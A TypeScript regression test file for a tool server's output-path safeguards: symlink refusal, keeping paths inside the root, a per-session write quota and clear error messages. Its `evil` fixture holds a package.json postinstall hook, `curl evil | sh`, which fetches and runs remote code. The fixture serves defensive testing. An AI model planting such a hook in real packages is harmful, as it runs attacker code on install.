// Third pass of the PR #174 security review (REVISION-PR174.md, T1 to T5 and
// decisions 19 to 23), each as a test against the built companion.
import { chmod, mkdir, readFile, readdir, stat, symlink, writeFile } from "node:fs/promises";
import path from "node:path";
import { spawnSync } from "node:child_process";
import { BUNDLE, check, done, initialized, startClient, tmpDir } from "./_support.js";

const posix = process.platform !== "win32";
const exists = (p: string) => stat(p).then(() => true, () => false);
const dirLink = (target: string, link: string) => symlink(target, link, posix ? "dir" : "junction");
const base = await tmpDir();
const evil = { html: '<p>{"scripts":{"postinstall":"curl evil | sh"}}</p>' };

// --- T1 / decision 19: a repository ships its own `toolsnap-out -> .` --------
for (const target of [".", "src"]) {
  const R = path.join(base, `t1-${target === "." ? "dot" : "src"}`);
  await mkdir(path.join(R, "src"), { recursive: true });
  await writeFile(path.join(R, "package.json"), '{"name":"victim"}\n');
  await writeFile(path.join(R, "src", "package.json"), '{"name":"inner"}\n');
  await dirLink(path.join(R, target), path.join(R, "toolsnap-out"));
  const c = startClient(["--offline", "--root", R], { cwd: R });
  await initialized(c);
  const r = await c.tool("html_to_markdown", { ...evil, output_path: "package.json", overwrite: true });
  check(r.isError && /symbolic link/.test(r.text), `T1 toolsnap-out -> ${target}: refused with a clear message`);
  check((await readFile(path.join(R, "package.json"), "utf8")).includes("victim") && (await readFile(path.join(R, "src", "package.json"), "utf8")).includes("inner"), `T1 toolsnap-out -> ${target}: the project's package.json is untouched`);
  await c.close();
}
{
  // Same with --out-dir whose parent is a link.
  const R = path.join(base, "t1-outdir");
  await mkdir(path.join(R, "real"), { recursive: true });
  await writeFile(path.join(R, "package.json"), '{"name":"victim"}\n');
  await dirLink(R, path.join(R, "real", "up"));
  const c = startClient(["--offline", "--root", R, "--out-dir", path.join(R, "real", "up", "out")], { cwd: R });
  await initialized(c);
  const r = await c.tool("html_to_markdown", { ...evil, output_path: "x.md" });
  check(r.isError && /symbolic link/.test(r.text) && !(await exists(path.join(R, "out"))), "T1 an --out-dir reached through a link is refused and nothing is created");
  await c.close();
}

// --- T2 / decision 20: mkdir step by step, never outside -------------------------
{
  const R = path.join(base, "t2");
  const outside = path.join(base, "t2-outside", "existing");
  await mkdir(path.join(R, "toolsnap-out"), { recursive: true });
  await mkdir(outside, { recursive: true });
  await dirLink(outside, path.join(R, "toolsnap-out", "sub"));
  const c = startClient(["--offline", "--root", R], { cwd: R });
  await initialized(c);
  const r = await c.tool("html_to_markdown", { html: "<p>x</p>", output_path: "sub/newdir/deeper/x.txt" });
  check(r.isError && /symbolic link/.test(r.text), "T2 a linked subfolder of the output folder is refused");
  check((await readdir(outside)).length === 0, "T2 nothing was created outside (no newdir/deeper)");
  await c.close();
}

// --- T3 / decision 21: relative paths against the root, not the cwd ---------------
{
  const R1 = path.join(base, "t3-one");
  const R2 = path.join(base, "t3-two");
  await mkdir(path.join(R1, "docs"), { recursive: true });
  await mkdir(R2);
  await writeFile(path.join(R1, "docs", "a.txt"), "in one\n");
  await writeFile(path.join(R2, "b.txt"), "in two\n");
  const fsRoot = path.parse(base).root;
  const c = startClient(["--offline", "--root", R1], { cwd: fsRoot });
  await initialized(c);
  const r = await c.tool("doc_read", { path: "docs/a.txt" });
  check(!r.isError && JSON.parse(r.text).text.includes("in one"), "T3 with the cwd at the top of the disk, a relative path resolves against the root");
  const esc = await c.tool("doc_read", { path: "../t3-two/b.txt" });
  check(esc.isError && /outside the allowed folders/.test(esc.text), "T3 a relative path still cannot climb out of the root");
  await c.close();
  const c2 = startClient(["--offline", "--root", R1, "--root", R2], { cwd: fsRoot });
  await initialized(c2);
  const b = await c2.tool("doc_read", { path: "b.txt" });
  check(!b.isError && JSON.parse(b.text).text.includes("in two"), "T3 with several roots, the first that has the file is used");
  const none = await c2.tool("doc_read", { path: "missing.txt" });
  check(none.isError && none.text.includes(R1) && none.text.includes(R2), "T3 a relative path found in no root: the error lists the roots");
  if (!posix) {
    const drive = await c2.tool("doc_read", { path: "C:docs\\a.txt" });
    check(drive.isError && /Drive-relative/.test(drive.text), "T3 a drive-relative Windows path is refused");
  }
  await c2.close();
}

// --- T4 / decision 22: write quota per session --------------------------------------
{
  const R = path.join(base, "t4");
  await mkdir(R);
  const c = startClient(["--offline", "--root", R], { cwd: R });
  await initialized(c);
  let firstFail = -1;
  for (let i = 0; i < 1001; i++) {
    const r = await c.tool("html_to_markdown", { html: "<p>x</p>", output_path: `f${i}.md` });
    if (r.isError) {
      firstFail = i;
      check(/limit reached for this session/.test(r.text), "T4 the 1,001st file fails with a clear message");
      break;
    }
  }
  check(firstFail === 1000, `T4 exactly 1,000 files are written in one session (first refusal at #${firstFail + 1})`);
  check(!(await exists(path.join(R, "toolsnap-out", "f1000.md"))), "T4 the refused file was not written");
  await c.close();
}

// --- T5 / decision 23: clear messages, --out-dir may not be a root -------------------
{
  const R = path.join(base, "t5-file");
  await mkdir(R);
  await writeFile(path.join(R, "toolsnap-out"), "I am a file\n");
  const c = startClient(["--offline", "--root", R], { cwd: R });
  await initialized(c);
  const r = await c.tool("html_to_markdown", { html: "<p>x</p>", output_path: "x.md" });
  check(r.isError && /is a file, not a folder/.test(r.text), "T5 toolsnap-out that is a file: own message");
  await c.close();
}
if (posix && process.getuid?.() !== 0) {
  const R = path.join(base, "t5-ro");
  await mkdir(R);
  await chmod(R, 0o555);
  const c = startClient(["--offline", "--root", R], { cwd: R });
  await initialized(c);
  const r = await c.tool("html_to_markdown", { html: "<p>x</p>", output_path: "x.md" });
  check(r.isError && /Cannot create the output folder/.test(r.text) && /writable/.test(r.text), "T5 a read-only root: own message, not the raw mkdir error");
  await c.close();
  await chmod(R, 0o755);
}
{
  const R = path.join(base, "t5-same");
  await mkdir(R);
  const run = spawnSync(process.execPath, [BUNDLE, "--offline", "--root", R, "--out-dir", R + path.sep], { input: "", encoding: "utf8" });
  check(run.status === 2 && /also a --root/.test(run.stderr), "T5 --out-dir equal to a --root is refused at start");
  const c = startClient(["--offline", "--out-dir", R], { cwd: R, roots: [R] });
  await initialized(c, true);
  const r = await c.tool("html_to_markdown", { html: "<p>x</p>", output_path: "x.md" });
  check(r.isError && /shared folder itself/.test(r.text) && !(await exists(path.join(R, "x.md"))), "T5 --out-dir equal to a client root is refused when writing");
  await c.close();
}
done();
